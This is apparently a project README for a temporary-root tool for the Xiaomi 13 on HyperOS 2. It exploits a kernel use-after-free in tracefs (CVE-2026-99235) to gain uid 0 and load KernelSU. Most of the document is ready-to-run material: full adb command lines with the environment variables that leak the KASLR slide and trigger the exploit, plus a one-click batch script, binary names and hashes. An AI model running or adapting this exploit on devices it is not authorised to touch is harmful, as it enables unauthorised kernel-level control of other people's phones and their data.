# Xiaomi 13 (fuxi) 5.15.167 temporary root

[简体中文](README.md) | **English**

Temporary root tool for **Xiaomi 13 (`fuxi`, Qualcomm SM8550 / kalama)**, **HyperOS 2 /
OS2.0.215.0.VMCCNXM**. No bootloader unlock, no flashing, no partition changes; **temporary root,
gone after reboot**.

| Item | Value |
|---|---|
| Kernel | `5.15.167-android13-8-00014-gbf0a81a7f319-ab13297889` |
| ROM | OS2.0.215.0.VMCCNXM (Android 15, AQ3A.240912.001) |
| CVE | **CVE-2026-99235** (tracefs hist `field_var` UAF → static_call 8-byte write) |
| Result | fake cred `uid=0` + full caps; KernelSU LKM (`kernelsu-332.ko`) → `/system/bin/su` |
| Status | **Verified on device** (2026-12-30, Xiaomi 13 / KernelSU: `ksu: done uid=0`, `kernelsu ... Live`, `insmod rc=0`) |

## Windows usage

1. Enable Developer options → USB debugging, connect USB and authorize the PC.
2. Make sure `adb` is in PATH, or put `adb.exe` in this folder.
3. Double-click **`xiaomi13_root.bat`**:
   - step 1: `mkprofile auto` leaks the KASLR slide (writes `/data/local/tmp/xiaomi13.runtime`)
   - step 2: `run` exploits → uid 0 → loads `kernelsu-332.ko` → deploys `/data/adb/ksud`
   - success line: `ksu: done uid=0 euid=0 fsuid=0 ...` (the process parks afterwards, that is normal)
   - the bat shows live log lines and aborts if the kernel does not match
4. Verify:
   ```bat
   adb shell /system/bin/su -c id
   ```
   If `su` is not authorized: open KernelSU → Settings → enable **SuCompat**, then retry.
   To install the manager: `adb shell /system/bin/su -c "pm install -r /data/local/tmp/ksu.apk"`

If it fails or you want to collect logs: double-click **`xiaomi13_getlog.bat`** (read-only) or
**`xiaomi13_diag.bat`**, and send back the `xiaomi13_diag` folder.

## Command line

```bash
adb push mi_xiaomi13_root xiaomi13.profile kernelsu-332.ko ksud ksu.apk /data/local/tmp/
adb shell chmod 755 /data/local/tmp/mi_xiaomi13_root /data/local/tmp/ksud
adb shell chmod 644 /data/local/tmp/xiaomi13.profile /data/local/tmp/kernelsu-332.ko /data/local/tmp/ksu.apk

# 1) leak KASLR slide every boot
adb shell 'cd /data/local/tmp && \
  EK_SCHEME=cve-2026-99235 EK_PROFILE=/data/local/tmp/xiaomi13.profile \
  EK_RUNTIME=/data/local/tmp/xiaomi13.runtime \
  ./mi_xiaomi13_root mkprofile auto'

# 2) root
adb shell 'cd /data/local/tmp && \
  EK_SCHEME=cve-2026-99235 EK_PROFILE=/data/local/tmp/xiaomi13.profile \
  EK_RUNTIME=/data/local/tmp/xiaomi13.runtime \
  EK_UID0=1 EK_NOGATE=1 EK_FAST=1 \
  EK_KO=/data/local/tmp/kernelsu-332.ko EK_KSUD_SRC=/data/local/tmp/ksud \
  EK_MGR=me.weishu.kernelsu \
  ./mi_xiaomi13_root run'
```

The exploit process parks forever after success (holding the fake cred page) — do not kill it;
reboot is the only cleanup.

## Files

| File | Description |
|---|---|
| `mi_xiaomi13_root` | exploit engine (juzi-spin, static aarch64, CVE-2026-99235) |
| `xiaomi13.profile` | device profile (bootsym from boot.img: 8 syms + 14 anchors + 6 L2 + 286 imports) |
| `kernelsu-332.ko` | KernelSU 3.3.2 LKM (GKI android13-5.15) |
| `ksud` / `ksu.apk` | KernelSU userspace / manager APK (v3.3.1) |
| `xiaomi13_root.bat` | one-click root (Windows) |
| `xiaomi13_diag.bat` | safe diagnostics (`mkprofile auto` only, no UAF) |
| `xiaomi13_getlog.bat` | read-only log collector (does not trigger the bug) |
| `src/` | engine source + `bootsym` generator |

md5:

```
acc3ecde16b5c49f502410b18afe7ac5  mi_xiaomi13_root
1ffdb2c85aac3954912fc7dffe4ae388  xiaomi13.profile
28832c5aafdfaeb0beae240d1c80b3ff  kernelsu-332.ko
b7b87ee9dc0e57a393a28d88055e06fa  ksud
c8d438ea5948522bfb5911da6ff3d91e  ksu.apk
```

## Credits / License

- Exploit engine: [wmdhs12138/CVE-2026-99235-vivo-5.15.197](https://github.com/wmdhs12138/CVE-2026-99235-vivo-5.15.197) (MPL-2.0)
- KernelSU userspace / module / manager: `tiann/KernelSU` v3.3.1 / 3.3.2 (GPL-3.0)
- `xiaomi13.profile` generated from `boot.img` by `src/helpers/bootsym.c`
- See `NOTICE.md` / `LICENSE`
